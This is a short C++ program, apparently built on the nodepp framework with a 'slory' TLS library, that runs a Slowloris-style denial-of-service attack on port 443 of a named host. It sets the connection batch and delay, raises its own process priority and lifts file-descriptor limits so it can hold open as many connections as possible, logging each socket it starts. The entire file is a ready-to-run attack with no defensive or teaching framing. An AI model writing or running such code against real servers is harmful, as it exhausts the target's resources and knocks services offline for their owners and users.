#include <nodepp/nodepp.h>
#include <slory/tls.h>
#include <nodepp/os.h>

using namespace nodepp;

void server(){

    slory_config_t args;

    args.host  = "spacesus.xyz";
    args.port  = 443 ;
    args.delay = 300 ;
    args.batch = 10  ;

    auto slory = slory::tls( args );
    
    slory.onSocket([=]( ssocket_t cli ){
        console::log( "slowlory started ->", cli.get_fd() );
    });

    slory.onError([=]( except_t err ){
        console::log( ">>", err );
    });

}

void onMain(){

    os::set_process_priority( os::PRIORITY::HIGH_PRIORITY );
    process::env::init( ".env" );

    os::set_hard_fileno( (uint)-1 );
    os::set_soft_fileno( (uint)-1 ); server();

}